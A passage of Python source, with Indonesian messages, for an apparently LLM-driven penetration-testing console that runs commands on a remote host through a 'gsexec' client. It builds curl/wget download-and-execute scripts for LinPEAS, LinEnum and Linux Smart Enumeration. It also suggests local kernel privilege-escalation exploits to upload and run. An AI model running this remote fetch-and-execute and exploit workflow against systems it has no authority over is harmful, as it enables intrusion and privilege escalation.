            echo "[{tool_label}] Script dimulai di background (PID: $bg_pid)"
            echo "[{tool_label}] Output akan disimpan di: $log_file"
            echo "[{tool_label}] Status akan disimpan di: $status_file"
            
            # Wait for script to start and generate some output
            sleep 3
            
            # Show initial output if available
            if [ -f "$log_file" ] && [ -s "$log_file" ]; then
                echo "[{tool_label}] Output awal (baris terakhir dari log):"
                tail -n {preview_lines} "$log_file"
                echo ""
            fi
            
            # Check if still running
            if kill -0 $bg_pid 2>/dev/null; then
                echo "[{tool_label}] Script masih berjalan di background."
                echo "[{tool_label}] Untuk memeriksa status, jalankan: ps -p $bg_pid"
                echo "[{tool_label}] Untuk melihat output, jalankan: tail -f $log_file"
                echo "[{tool_label}] Untuk melihat hasil akhir, jalankan: cat $log_file"
            else
                # Process finished already
                wait $bg_pid 2>/dev/null
                final_status=$?
                if [ -f "$status_file" ]; then
                    final_status=$(cat "$status_file")
                fi
                echo "[{tool_label}] Script selesai (status: $final_status)"
                echo "[{tool_label}] Output lengkap:"
                tail -n {preview_lines} "$log_file"
                exit $final_status
            fi
            exit 0
            """
        ).strip()
    else:
        # Original synchronous execution
        script = textwrap.dedent(
            f"""
            tmp=$(mktemp /tmp/{tool_label}.XXXXXX) || exit 1
            cleanup() {{
                rm -f "$tmp"
            }}
            trap cleanup EXIT INT TERM
            if command -v curl >/dev/null 2>&1; then
                curl -fsSL {shlex.quote(url)} -o "$tmp"
            elif command -v wget >/dev/null 2>&1; then
                wget -qO "$tmp" {shlex.quote(url)}
            else
                echo "[{tool_label}] curl/wget tidak tersedia untuk mengunduh skrip." >&2
                exit 127
            fi
            chmod +x "$tmp"
            log_file="/tmp/{tool_label}-$(date +%s).log"
            bash "$tmp"{args_segment} >"$log_file" 2>&1
            status=$?
            preview_lines={preview_lines}
            echo "[{tool_label}] Output lengkap tersimpan di $log_file"
            echo "[{tool_label}] Cuplikan akhir (tail -n $preview_lines):"
            tail -n "$preview_lines" "$log_file"
            exit $status
            """
        ).strip()
    return script


def _execute_remote_script(
    remote: "GsexecClient",
    tool_label: str,
    url: str,
    default_args: str,
    user_args: Optional[str],
    default_preview: int,
    default_timeout: int,
    preview_lines: Optional[int] = None,
    timeout: Optional[int] = None,
) -> Dict[str, Any]:
    args = _normalize_script_args(user_args, default_args)
    preview = _coerce_positive_int(
        preview_lines,
        default_preview,
        minimum=10,
        maximum=MAX_PREVIEW_LINES,
    )
    effective_timeout = _coerce_positive_int(
        timeout,
        default_timeout,
        minimum=DEFAULT_GSEXEC_TIMEOUT,
        maximum=MAX_SCRIPT_TIMEOUT,
    )
    
    # For linpeas, limit timeout to 6 minutes (360 seconds) to avoid gsexec connection timeout
    # gsexec appears to timeout after ~7 minutes, so we use 6 minutes to be safe
    # If linpeas needs more time, it will run in background automatically
    if tool_label == "linpeas" and effective_timeout > 360:
        use_background = True
        command = _build_remote_fetch_command(tool_label, url, args, preview, use_background)
        # Use shorter timeout for background execution
        command_timeout = 60  # 1 minute should be enough to start and get initial output
    else:
        use_background = False
        command = _build_remote_fetch_command(tool_label, url, args, preview, use_background)
        # Limit timeout to 6 minutes for linpeas to avoid gsexec timeout
        command_timeout = min(360, effective_timeout) if tool_label == "linpeas" else effective_timeout
    
    payload = {"command": command, "timeout": command_timeout}
    return remote.send(payload)


def _truncate_output(text: str, max_lines: int = 200, max_chars: int = 5000) -> str:
    stripped = (text or "").strip()
    if not stripped:
        return ""
    lines = stripped.splitlines()
    truncated = False
    if len(lines) > max_lines:
        lines = lines[:max_lines]
        truncated = True
    snippet = "\n".join(lines)
    if len(snippet) > max_chars:
        snippet = snippet[:max_chars]
        truncated = True
    if truncated:
        snippet += "\n...[dipotong]"
    return snippet


def _format_script_result(tool_label: str, result: Dict[str, Any]) -> str:
    status = (result.get("status") or "error").upper()
    returncode = result.get("returncode")
    header = f"{tool_label} selesai (status: {status}"
    if returncode is not None:
        header += f", kode keluar: {returncode}"
    header += ")"

    command = result.get("command")
    sections: List[str] = [header]
    if command:
        sections.append(f"Perintah: {command}")

    stdout = _truncate_output(result.get("stdout") or "")
    stderr = _truncate_output(result.get("stderr") or "")

    if stdout:
        sections.append("")
        sections.append(stdout)

    if stderr:
        sections.append("")
        sections.append("[stderr]")
        sections.append(stderr)

    if not stdout and not stderr and result.get("error"):
        sections.append("")
        sections.append(str(result["error"]))

    return "\n".join(part for part in sections if part).strip()


def _is_linpeas_request(user_text: str) -> bool:
    return _contains_keyword(user_text, LINPEAS_KEYWORDS)


def _is_linenum_request(user_text: str) -> bool:
    return _contains_keyword(user_text, LINENUM_KEYWORDS)


def _is_lse_request(user_text: str) -> bool:
    return _contains_keyword(user_text, LSE_KEYWORDS)


def _is_additional_exploit_request(user_text: str) -> bool:
    return _contains_keyword(user_text, ADDITIONAL_EXPLOIT_KEYWORDS)


def _execute_linpeas(
    remote: "GsexecClient",
    options: Optional[str] = None,
    preview_lines: Optional[int] = None,
    timeout: Optional[int] = None,
) -> Dict[str, Any]:
    return _execute_remote_script(
        remote,
        "linpeas",
        LINPEAS_SOURCE_URL,
        LINPEAS_DEFAULT_ARGS,
        options,
        LINPEAS_PREVIEW_LINES,
        LINPEAS_DEFAULT_TIMEOUT,
        preview_lines,
        timeout,
    )


def _execute_linenum(
    remote: "GsexecClient",
    options: Optional[str] = None,
    preview_lines: Optional[int] = None,
    timeout: Optional[int] = None,
) -> Dict[str, Any]:
    return _execute_remote_script(
        remote,
        "linenum",
        LINENUM_SOURCE_URL,
        LINENUM_DEFAULT_ARGS,
        options,
        LINENUM_PREVIEW_LINES,
        LINENUM_DEFAULT_TIMEOUT,
        preview_lines,
        timeout,
    )


def _execute_lse(
    remote: "GsexecClient",
    options: Optional[str] = None,
    preview_lines: Optional[int] = None,
    timeout: Optional[int] = None,
) -> Dict[str, Any]:
    return _execute_remote_script(
        remote,
        "lse",
        LSE_SOURCE_URL,
        LSE_DEFAULT_ARGS,
        options,
        LSE_PREVIEW_LINES,
        LSE_DEFAULT_TIMEOUT,
        preview_lines,
        timeout,
    )


def _run_linpeas_formatted(remote: "GsexecClient", options: Optional[str]) -> str:
    try:
        result = _execute_linpeas(remote, options)
    except RemoteExecutionError as exc:
        return f"Gagal menjalankan LinPEAS: {exc}"
    except Exception as exc:  # pragma: no cover - defensive
        return f"Terjadi kesalahan internal LinPEAS: {exc}"
    return _format_script_result("LinPEAS", result)


def _run_linenum_formatted(remote: "GsexecClient", options: Optional[str]) -> str:
    try:
        result = _execute_linenum(remote, options)
    except RemoteExecutionError as exc:
        return f"Gagal menjalankan LinEnum: {exc}"
    except Exception as exc:  # pragma: no cover - defensive
        return f"Terjadi kesalahan internal LinEnum: {exc}"
    return _format_script_result("LinEnum", result)


def _run_lse_formatted(remote: "GsexecClient", options: Optional[str]) -> str:
    try:
        result = _execute_lse(remote, options)
    except RemoteExecutionError as exc:
        return f"Gagal menjalankan LSE (Linux Smart Enumeration): {exc}"
    except Exception as exc:  # pragma: no cover - defensive
        return f"Terjadi kesalahan internal LSE: {exc}"
    return _format_script_result("Linux Smart Enumeration", result)


def _suggest_external_exploits(kernel_version: Optional[str]) -> str:
    external_entries = [
        entry for entry in KERNEL_EXPLOITS if entry.get("origin") == "external"
    ]
    if not external_entries:
        return (
            "Temuan:\n- Tidak ada exploit tambahan yang terindeks di `tools/Linux-Privilege-Escalation-Exploits`.\n"
            "Analisis: Repositori eksternal kosong atau belum dipindai.\n"
            "Tindakan Berikutnya: Tambahkan exploit ke folder tersebut lalu jalankan ulang klien."
        )

    external_entries = sorted(
        external_entries,
        key=lambda entry: entry.get("description", ""),
    )
    matches: List[Dict[str, Any]] = []
    header: str
    if kernel_version:
        matches = [
            entry for entry in _match_kernel_exploits(kernel_version)
            if entry.get("origin") == "external"
        ]
    if matches:
        header = (
            f"Temuan:\n- Ditemukan exploit tambahan untuk kernel {kernel_version} "
            "di folder `tools/Linux-Privilege-Escalation-Exploits`:"
        )
    else:
        header = (
            "Temuan:\n- Tidak ada exploit di repositori eksternal yang cocok langsung dengan kernel saat ini. "
            "Berikut beberapa opsi umum yang mungkin relevan:"
        )
        matches = external_entries[:10]

    lines: List[str] = [header]
    for entry in matches[:10]:
        version_info = ""
        if "exact_version" in entry:
            version_info = f"versi {entry['exact_version']}"
        else:
            version_info = f"rentang {entry['min_version']} - {entry['max_version']}"
        lines.append(
            f"- {entry.get('description', 'Exploit')} "
            f"({version_info}, tipe {entry.get('type','?')}) -> `tools/{entry['filename']}`"
        )

    analysis = (
        "Analisis: Exploit berikut berasal dari repositori lokal dan memerlukan kompilasi/"
        "penyesuaian manual sebelum dijalankan. Pastikan dependensi (gcc, python, perl, dll.) tersedia di target."
    )
    tindakan = (
        "Tindakan Berikutnya: pilih exploit yang paling sesuai, unggah menggunakan helper upload "
        "atau jalankan via `remote_shell`, dan verifikasi hasil (mis. `id`)."
    )
    lines.extend(["", f"Analisis: {analysis}", f"Tindakan Berikutnya: {tindakan}"])
    return "\n".join(lines)


def _tool_linpeas(remote: "GsexecClient", args: Dict[str, Any]) -> Dict[str, Any]:
    return _execute_linpeas(
        remote,
        args.get("options"),
        args.get("preview_lines"),
        args.get("timeout"),
    )


def _tool_linenum(remote: "GsexecClient", args: Dict[str, Any]) -> Dict[str, Any]:
    return _execute_linenum(
        remote,
        args.get("options"),
        args.get("preview_lines"),
        args.get("timeout"),
    )


def _tool_lse(remote: "GsexecClient", args: Dict[str, Any]) -> Dict[str, Any]:
    return _execute_lse(
        remote,
        args.get("options"),
        args.get("preview_lines"),
        args.get("timeout"),
    )


SCRIPT_TOOL_REGISTRY: Dict[str, Tuple[Callable[["GsexecClient", Dict[str, Any]], Dict[str, Any]], str]] = {
    "run_linpeas": (_tool_linpeas, "LinPEAS"),
    "run_linenum": (_tool_linenum, "LinEnum"),
    "run_lse": (_tool_lse, "Linux Smart Enumeration"),
}


OS_KEYWORDS = [
    " os",
    "os ",
    "operating system",
    "sistem operasi",
]

OS_QUESTION_HINTS = [
    "?",
    "apa",
    "informasi",
    "info",
    "cek",
    "sebutkan",
    "yang digunakan",
    "yang dipakai",
    "digunakan",
    "dipakai",
    "pakai",
    "running",
]


def _is_os_query(user_text: str) -> bool:
    normalized = user_text.strip().lower()
    if not normalized:
        return False

    if normalized in {"os", "os?", "sebutkan os", "info os", "informasi os"}:
        return True

    matches_keyword = any(keyword in normalized for keyword in OS_KEYWORDS)
    if not matches_keyword:
        return False

    if any(hint in normalized for hint in OS_QUESTION_HINTS):
        return True

    return False


def _parse_os_release(stdout: str) -> Dict[str, str]:
    data: Dict[str, str] = {}
    for line in stdout.splitlines():
        if "=" not in line:
            continue
        key, value = line.split("=", 1)
        value = value.strip().strip('"').strip("'")
        data[key.strip()] = value
    return data


def _format_os_summary(
    pretty_name: Optional[str],
    name: Optional[str],
    version: Optional[str],
    version_id: Optional[str],
    kernel: Optional[str],
) -> str:
    if pretty_name:
        os_line = pretty_name
    elif name and version:
        os_line = f"{name} {version}"
    elif name and version_id:
        os_line = f"{name} {version_id}"
    elif name:
        os_line = name
    else:
        os_line = "Tidak dapat menentukan OS dari /etc/os-release."

    kernel_line = kernel or "Kernel tidak diketahui"
    combined = f"OS: {os_line}\nKernel: {kernel_line}"
    return combined.strip()


def _handle_os_request(remote: GsexecClient) -> str:
    os_release_result = remote.send({"command": "cat /etc/os-release", "timeout": 10})
    pretty_name = name = version = version_id = None

    if (os_release_result.get("status") or "").lower() in {"success", "ok", "partial"}:
        release_map = _parse_os_release(os_release_result.get("stdout", ""))
        pretty_name = release_map.get("PRETTY_NAME")
        name = release_map.get("NAME")
        version = release_map.get("VERSION")
        version_id = release_map.get("VERSION_ID")
    else:
        error_text = (
            os_release_result.get("error")
            or os_release_result.get("stderr")
            or os_release_result.get("stdout")
        )
        if error_text:
            return textwrap.dedent(
                f"""\
Tidak bisa mengambil informasi OS dari /etc/os-release.
Detail: {error_text.strip()}"""
            ).strip()

    kernel_result = remote.send({"command": "uname -srm", "timeout": 10})
    kernel_line = ""
    if (kernel_result.get("status") or "").lower() in {"success", "ok", "partial"}:
        kernel_line = (kernel_result.get("stdout") or "").strip()
    else:
        kernel_line = kernel_result.get("stdout") or kernel_result.get("stderr") or ""

    return _format_os_summary(pretty_name, name, version, version_id, kernel_line.strip())


def _sanitize_tool_command(command: str) -> str:
    sanitized = command.strip()
    if not sanitized:
        return sanitized
    try:
        tokens = shlex.split(sanitized)
    except ValueError:
        return sanitized

    sudo_index = None
    for idx, token in enumerate(tokens):
        if token == "sudo" or token.endswith("/sudo"):
            sudo_index = idx
            break
    if sudo_index is None:
        return sanitized

    has_list_flag = False
    has_non_interactive = False
    for token in tokens[sudo_index + 1 :]:
        if token == "-n" or token == "--non-interactive":
            has_non_interactive = True
        elif token == "-l" or token == "--list":
            has_list_flag = True
        elif token.startswith("-") and not token.startswith("--"):
            flags = token[1:]
            if "l" in flags:
                has_list_flag = True
            if "n" in flags:
                has_non_interactive = True
    if not has_non_interactive:
        insert_index = sudo_index + 1
        tokens.insert(insert_index, "-n")

    return " ".join(shlex.quote(token) for token in tokens)


INTERACTIVE_BLOCKED = {
    "less",
    "more",
    "most",
    "tailf",
    "watch",
    "top",
    "htop",
    "nano",
    "vi",
    "vim",
    "nvim",
    "passwd",
    "su",
    "login",
    "ssh",
    "sftp",
    "scp",
    "ftp",
    "telnet",
    "mysql",
    "psql",
    "sqlite3",
}


def _adjust_command_for_noninteractive(command: str) -> Tuple[str, Optional[str]]:
    try:
        tokens = shlex.split(command)
    except ValueError:
        return command, None

    if not tokens:
        return command, None

    first_token = tokens[0]
    base_cmd = os.path.basename(first_token).lower()

    if base_cmd == "man":
        topic = " ".join(tokens[1:]) if len(tokens) > 1 else ""
        suggestion = "Gunakan perintah '<command> --help' atau baca dokumentasi resmi."
        if topic:
            suggestion = (
                f"Gunakan perintah '{shlex.quote(topic)} --help' atau cari referensi daring."
            )
        return "", (
            "Perintah 'man' membutuhkan pager interaktif sehingga tidak didukung di mode ini. "
            f"{suggestion}"
        )

    if base_cmd in INTERACTIVE_BLOCKED:
        return "", (
            f"Perintah '{base_cmd}' membutuhkan sesi interaktif/TUI sehingga tidak dapat dijalankan "
            "melalui remote_shell. Cari alternatif non-interaktif atau gunakan alat lain."
        )

    return command, None


def _post_process_timeout(payload: Dict[str, Any]) -> None:
    command = payload.get("command", "")
    heavy_find = "find /" in command and "-maxdepth" not in command
    if heavy_find:
        timeout = payload.get("timeout")
        try:
            timeout_val = int(timeout) if timeout is not None else None
        except (TypeError, ValueError):
            timeout_val = None
        if timeout_val is None or timeout_val < LONG_RUNNING_TIMEOUT:
            payload["timeout"] = LONG_RUNNING_TIMEOUT


def _prepare_tool_invocations(args: Dict[str, Any]) -> Tuple[List[Dict[str, Any]], Optional[str]]:
    if not isinstance(args, dict):
        return [], "Argumen tool harus berupa JSON object."

    base = dict(args)
    command = str(base.get("command", "")).strip()

    if not command:
        return [], "Argumen 'command' (wajib) tidak ada atau kosong."

    if len(command) > MAX_COMMAND_LENGTH:
        return [], (
            "Perintah terlalu panjang. Bagi menjadi beberapa langkah enumerasi yang lebih kecil."
        )

    if "$(" in command:
        return [], (
            "Hindari command substitution kompleks dalam satu perintah. Jalankan setiap perintah secara terpisah."
        )

    commands = _split_tool_command(command)

    if len(commands) > MAX_MULTI_COMMANDS:
        return [], (
            f"Terdapat {len(commands)} perintah. Tolong pecah menjadi maksimal {MAX_MULTI_COMMANDS} per panggilan."
        )

    current_wd = str(base.get("working_directory", "") or "").strip() or None
    payloads: List[Dict[str, Any]] = []
    for cmd in commands:
        payload = dict(base)
        tokens: Optional[List[str]] = None
        try:
            tokens = shlex.split(cmd)
        except ValueError:
            tokens = None

        cd_handled = False
        if tokens and tokens[0] == "cd":
            target = tokens[1] if len(tokens) > 1 else ""
            if target in ("", "~"):
                current_wd = "/root"
                cd_handled = True
            elif target == "-":
                cd_handled = False
            elif target.startswith("/"):
                current_wd = posixpath.normpath(target) or "/"
                cd_handled = True
            elif current_wd:
                derived = posixpath.normpath(posixpath.join(current_wd, target))
                current_wd = derived or "/"
                cd_handled = True

        if cd_handled:
            continue

        adjusted_cmd, adjust_error = _adjust_command_for_noninteractive(cmd)
        if adjust_error:
            return [], adjust_error
        cmd = adjusted_cmd

        payload["command"] = _sanitize_tool_command(cmd)
        if current_wd:
            payload["working_directory"] = current_wd
        elif "working_directory" in payload:
            payload.pop("working_directory", None)
        _post_process_timeout(payload)
        payloads.append(payload)

    return payloads, None


def _serialize_remote_result(result: Dict[str, Any]) -> str:
    """Merangkum hasil pemanggilan tool untuk log CLI."""
    if result.get("multi_command"):
        status = (result.get("status") or "").lower()
        count = result.get("count") or len(result.get("results", []))
        prefix = "OK" if status in {"success", "ok"} else "WARN" if status == "partial" else "ERROR"
        return f"{prefix} multi[{count} perintah]"

    status = (result.get("status") or "").lower()

    if status in {"success", "ok"}:
        stdout = (result.get("stdout") or "").strip()
        stderr = (result.get("stderr") or "").strip()
        returncode = result.get("returncode")

        def _trim(text: str) -> str:
            return (text[:90] + "...") if len(text) > 90 else text

        if stdout:
            return f"OK stdout[{_trim(stdout)}]"
        if stderr:
            return f"OK stderr[{_trim(stderr)}]"
        if returncode is not None:
            return f"OK (returncode={returncode})"
        return "OK (tanpa output)"

    error = result.get("error") or result.get("stderr") or "Unknown error"
    if isinstance(error, str):
        error_summary = (error[:90] + "...") if len(error) > 90 else error
    else:
        error_summary = repr(error)
    return f"ERROR ({error_summary})"


def _print_assistant_message(
    content: str,
    *,
    title: Optional[str] = None,
    style: str = "cyan",
) -> None:
    """Mencetak pesan non-streaming (fallback) dengan tampilan yang lebih rapi."""
    message = content.strip()
    if not message:
        return

    if console and Panel:
        renderable: Any
        if Markdown:
            try:
                renderable = Markdown(message)
            except Exception:
                renderable = message
        else:
            renderable = message
        panel_title = title or "assistant"
        try:
            console.print(
                Panel(
                    renderable,
                    border_style=style,
                    title=panel_title,
                    expand=False,
                )
            )
        except Exception:
            prefix = _render_assistant_prefix()
            print(prefix + (f"[{panel_title}] " if title else "") + message)
    else:
        prefix = _render_assistant_prefix()
        if title:
            print(prefix + f"[{title}]\n{message}")
        else:
            print(prefix + message)

    _log_history("assistant", message)


def _request_completion(
    client: Union[Groq, Any],  # Groq atau OpenAI (DeepInfra)
    messages: List[Dict[str, Any]],
    model: str,
    use_tools: bool = True,
    stream: bool = False, # PERUBAHAN: Menambahkan parameter stream
) -> Any:
    kwargs: Dict[str, Any] = {
        "model": model,
        "messages": messages,
        "stream": stream, # PERUBAHAN: Meneruskan parameter stream
    }
    if use_tools:
        kwargs["tools"] = TOOLS
        kwargs["tool_choice"] = "auto"
    else:
        # PERUBAHAN: Jika tidak pakai tool, pastikan tool_choice="none"
        # Ini penting untuk request streaming final
        kwargs["tool_choice"] = "none"

    return client.chat.completions.create(**kwargs)


def _message_to_dict(message: Any) -> Dict[str, Any]:
    """Mengonversi objek pesan non-streaming dari Groq ke dict standar."""
    data: Dict[str, Any] = {
        "role": message.role,
        "content": message.content or "",
    }
    tool_calls = getattr(message, "tool_calls", None)
    if tool_calls:
        data["tool_calls"] = []
        for call in tool_calls:
            function = call.function
            data["tool_calls"].append(
                {
                    "id": call.id,
                    "type": call.type,
                    "function": {
                        "name": function.name,
                        "arguments": function.arguments,
                    },
                }
            )
    return data

# --- PERUBAHAN: Refactor - Logika eksekusi tool dipisah ke fungsi sendiri ---
def _mask_secret(secret: str, keep: int = 4) -> str:
    secret = secret or ""
    if not secret:
        return "<no-secret>"
    if keep <= 0 or len(secret) <= keep * 2:
        visible = secret[: max(0, keep)]
        masked_len = max(0, len(secret) - len(visible))
        return visible + ("*" * masked_len)
    return f"{secret[:keep]}...{secret[-keep:]}"


def _format_gsexec_banner(secret: str, command: Optional[str]) -> Optional[str]:
    if not command:
        return None
    safe_command = command.replace('"', '\\"')
    masked_secret = _mask_secret(secret)
    return f"╰─ gsexec {masked_secret} \"{safe_command}\" ─╯"


def _print_indented_lines(
    text: str, indent: str = "    ", prefix_first: bool = True
) -> None:
    lines = text.splitlines()
    if not lines:
        return
    for idx, line in enumerate(lines):
        if idx == 0 and not prefix_first:
            print(f"{indent.rstrip()}{line}")
        else:
            print(f"{indent}{line}")


def _print_single_tool_result(
    result: Dict[str, Any], secret: str, indent: str = "    "
) -> None:
    banner = _format_gsexec_banner(secret, result.get("command"))
    if banner:
        print(f"{indent}{banner}")

    stdout = (result.get("stdout") or "").strip()
    stderr = (result.get("stderr") or "").strip()
    metadata = result.get("metadata")
    status = (result.get("status") or "").lower()
    error_text = result.get("error")
    raw_stdout = result.get("raw_stdout")
    show_raw = get_config("settings.gsexec_show_raw", False)

    if stdout:
        _print_indented_lines(stdout, indent + "  ")
    elif show_raw and raw_stdout:
        _print_indented_lines(raw_stdout.strip(), indent + "  ")
    elif status in {"success", "ok"}:
        _print_indented_lines("[tidak ada output]", indent + "  ")

    if stderr:
        print()
        _print_indented_lines("stderr:", indent)
        _print_indented_lines(stderr, indent + "  ")

    if metadata:
        print()
        _print_indented_lines("metadata:", indent)
        _print_indented_lines(metadata, indent + "  ")

    if status not in {"success", "ok"} and error_text:
        print()
        _print_indented_lines(f"error: {error_text}", indent)


def _print_tool_result_details(
    result: Dict[str, Any], secret: str, indent: str = "    "
) -> None:
    if result.get("multi_command"):
        for entry in result.get("results") or []:
            command = entry.get("command")
            sub_result = entry.get("result") or {}
            banner = _format_gsexec_banner(secret, command)
            if banner:
                print(f"{indent}{banner}")
            _print_single_tool_result(sub_result, secret, indent=indent + "    ")
            print()
        return

    _print_single_tool_result(result, secret, indent)


def _handle_tool_calls(
    tool_calls: List[Dict[str, Any]], remote: GsexecClient
) -> Tuple[List[Dict[str, Any]], List[str]]:
    """
    Mengeksekusi tool call yang diminta model dan mengembalikan
    list berisi pesan hasil (tool result messages) untuk history.
    """
    tool_result_messages: List[Dict[str, Any]] = []
    extra_messages: List[str] = []
    print(f"[*] Model meminta {C.YELLOW}{len(tool_calls)} tool call{C.RESET}. Menjalankan...")

    for index, call in enumerate(tool_calls, start=1):
        func_name = call["function"]["name"]
        arguments_str = call["function"]["arguments"]
        print(f"    -> Memanggil: {C.YELLOW}{func_name}({arguments_str}){C.RESET}")

        if index > MAX_TOOL_CALLS_PER_TURN:
            result = {
                "status": "error",
                "error": (
                    f"Batas {MAX_TOOL_CALLS_PER_TURN} tool call per langkah terlampaui. "
                    "Berikan rangkuman lalu lanjutkan di langkah berikutnya."
                ),
                "tool_call_index": index,
            }
            print(f"    <- Hasil: {_serialize_remote_result(result)}")
            result_for_model = _prepare_tool_result_for_model(result)
            tool_result_messages.append(
                {
                    "role": "tool",
                    "tool_call_id": call["id"],
                    "name": func_name,
                    "content": json.dumps(result_for_model, ensure_ascii=False),
                }
            )
            continue

        try:
            args_dict = json.loads(arguments_str)
        except json.JSONDecodeError as exc:
            result = {
                "status": "error",
                "error": f"Argumen tool tidak valid (bukan JSON): {exc}",
                "raw": arguments_str,
            }
        else:
            script_entry = SCRIPT_TOOL_REGISTRY.get(func_name)
            if script_entry:
                handler, label = script_entry
                with Spinner(f"{C.CYAN}      Menjalankan {label}...{C.RESET}"):
                    try:
                        result = handler(remote, args_dict)
                    except RemoteExecutionError as exc:
                        result = {"status": "error", "error": str(exc)}
                    except Exception as exc:  # pragma: no cover - defensive
                        result = {
                            "status": "error",
                            "error": f"Gagal menjalankan {label}: {exc}",
                        }
            else:
                payloads, validation_error = _prepare_tool_invocations(args_dict)
                if validation_error:
                    result = {
                        "status": "error",
                        "error": validation_error,
                        "command": args_dict.get("command", ""),
                    }
                elif not payloads:
                    result = {
                        "status": "error",
                        "error": "Tidak ada perintah yang dapat dijalankan.",
                    }
                elif len(payloads) == 1:
                    payload = payloads[0]
                    with Spinner(f"{C.CYAN}      Menjalankan perintah di server...{C.RESET}"):
                        try:
                            result = remote.send(payload)
                        except RemoteExecutionError as exc:
                            result = {"status": "error", "error": str(exc)}
                else:
                    multi_results: List[Dict[str, Any]] = []
                    all_success = True
                    for sub_index, payload in enumerate(payloads, start=1):
                        print(
                            f"      {C.CYAN}• Perintah #{sub_index}:{C.RESET} {payload['command']}"
                        )
                        with Spinner(f"{C.CYAN}        ↳ Eksekusi...{C.RESET}"):
                            try:
                                sub_result = remote.send(payload)
                            except RemoteExecutionError as exc:
                                sub_result = {"status": "error", "error": str(exc)}
                        status = (sub_result.get("status") or "").lower()
                        if status not in {"success", "ok"}:
                            all_success = False
                        multi_results.append(
                            {
                                "command": payload["command"],
                                "result": sub_result,
                            }
                        )
                    result = {
                        "status": "success" if all_success else "partial",
                        "multi_command": True,
                        "count": len(multi_results),
                        "results": multi_results,
                    }
        
        print(f"    <- Hasil: {_serialize_remote_result(result)}")
        _print_tool_result_details(result, remote.secret, indent="    ")
        result_for_model = _prepare_tool_result_for_model(result)
        tool_result_messages.append(
            {
                "role": "tool",
                "tool_call_id": call["id"],
                "name": func_name,
                "content": json.dumps(result_for_model, ensure_ascii=False),
            }
        )
        _log_history("tool", f"{func_name}: {json.dumps(result, ensure_ascii=False)}")

        alerts = []
        alert_msg = _analyze_sudo_tool_result(result)
        if alert_msg:
            alerts.append(alert_msg)
        if result.get("multi_command"):
            for item in result.get("results") or []:
                sub_result = item.get("result")
                if isinstance(sub_result, dict):
                    sub_alert = _analyze_sudo_tool_result(sub_result)
                    if sub_alert:
                        alerts.append(sub_alert)
        for alert in alerts:
            if alert not in extra_messages:
                extra_messages.append(alert)
    
    print(f"[*] Mengirimkan {len(tool_result_messages)} hasil tool kembali ke model...")
    return tool_result_messages, extra_messages
# -------------------------------------------------------------------------

# --- PERUBAHAN: Refactor - Logika streaming dipisah ke fungsi sendiri ---
def _stream_final_response(
    client: Union[Groq, Any],  # Groq atau OpenAI (DeepInfra)
    history: List[Dict[str, Any]], 
    model: str
) -> Dict[str, Any]:
    """
    Meminta respons final (text-only) ke model dan men-stream-nya
    ke konsol. Mengembalikan pesan assistant lengkap untuk disimpan ke history.
    """
    prefix = _render_assistant_prefix()
    print(prefix, end="", flush=not console or not Markdown)
    full_content = ""
    try:
        # Meminta model untuk respons *tanpa* alat, karena ini adalah jawaban akhir
        stream = _request_completion(
            client, history, model, use_tools=False, stream=True
        )
        
        for chunk in stream:
            content = chunk.choices[0].delta.content
            if content:
                full_content += content
                if not console or not Markdown:
                    print(content, end="", flush=True)

        if console and Markdown:
            if full_content.strip():
                console.print(Markdown(full_content.strip()))
            else:
                print()
        else:
            print()
        _log_history("assistant", full_content.strip())
        return {"role": "assistant", "content": full_content}

    except Exception as exc:
        print(f"\n{C.RED}[!] Gagal streaming respons: {exc}{C.RESET}")
        # Fallback ke pesan error
        error_msg = f"[Error saat streaming: {exc}]"
        _log_history("assistant", error_msg)
        return {"role": "assistant", "content": error_msg}
# -------------------------------------------------------------------------


def _gemini_args_to_dict(raw_args: Any) -> Dict[str, Any]:
    if raw_args is None:
        return {}
    if isinstance(raw_args, dict):
        return raw_args
    try:
        return {k: v for k, v in raw_args.items()}
    except AttributeError:
        pass
    try:
        return json.loads(raw_args.to_json())  # type: ignore[attr-defined]
    except Exception:
        pass
    try:
        return json.loads(json.dumps(raw_args))
    except Exception:
        return {}


def _gemini_react_response(
    model: Any,
    thread: List[Dict[str, Any]],
    history: List[Dict[str, Any]],
    remote: GsexecClient,
) -> None:
    call_counter = itertools.count(1)
    empty_retry_count = 0
    max_empty_retries = 2

    while True:
        response = model.generate_content(thread, stream=False)
        candidate = response.candidates[0]
        parts = getattr(candidate, "content", None)
        if parts is None:
            text = getattr(candidate, "text", "") or ""
            stripped = text.strip()
            if not stripped and empty_retry_count < max_empty_retries:
                empty_retry_count += 1
                follow_up = (
                    "Tolong berikan ringkasan singkat temuan utama serta langkah rekomendasi berikutnya "
                    "berdasarkan output perintah sebelumnya."
                )
                history.append({"role": "user", "content": follow_up})
                _prune_history(history)
                thread.append({"role": "user", "parts": [{"text": follow_up}]})
                continue
            text = stripped or "[Gemini tidak mengembalikan teks]"
            _print_assistant_message(text)
            history.append({"role": "assistant", "content": text})
            _prune_history(history)
            thread.append({"role": "model", "parts": [{"text": text}]})
            return

        content_parts = list(parts.parts)
        text_chunks: List[str] = []
        function_calls: List[Any] = []

        for part in content_parts:
            fn_call = getattr(part, "function_call", None)
            if fn_call:
                function_calls.append(fn_call)
                continue
            text = getattr(part, "text", None)
            if text:
                text_chunks.append(text)

        if function_calls:
            for fn_call in function_calls:
                call_id = f"gemini-call-{next(call_counter)}"
                args_dict = _gemini_args_to_dict(getattr(fn_call, "args", None))
                arguments_str = json.dumps(args_dict, ensure_ascii=False)
                assistant_msg = {
                    "role": "assistant",
                    "content": "",
                    "tool_calls": [
                        {
                            "id": call_id,
                            "type": "function",
                            "function": {
                                "name": getattr(fn_call, "name", "remote_shell"),
                                "arguments": arguments_str,
                            },
                        }
                    ],
                }
                history.append(assistant_msg)
                _prune_history(history)

                tool_msgs, extra_msgs = _handle_tool_calls(
                    assistant_msg["tool_calls"], remote
                )
                history.extend(tool_msgs)
                _prune_history(history)

                try:
                    tool_result_payload = json.loads(tool_msgs[-1]["content"])
                except (IndexError, json.JSONDecodeError):
                    tool_result_payload = {"status": "error", "error": "Hasil tool tidak valid."}

                thread.append(
                    {
                        "role": "function",
                        "parts": [
                            {
                                "function_response": {
                                    "name": getattr(fn_call, "name", "remote_shell"),
                                    "response": tool_result_payload,
                                }
                            }
                        ],
                    }
                )
                for message in extra_msgs:
                    _print_assistant_message(
                        message,
                        title="sudo alert",
                        style="yellow",
                    )
                    history.append({"role": "assistant", "content": message})
                    _prune_history(history)
                    thread.append({"role": "model", "parts": [{"text": message}]})

            continue

        text_combined = "".join(text_chunks).strip()
        if not text_combined and empty_retry_count < max_empty_retries:
            empty_retry_count += 1
            follow_up = (
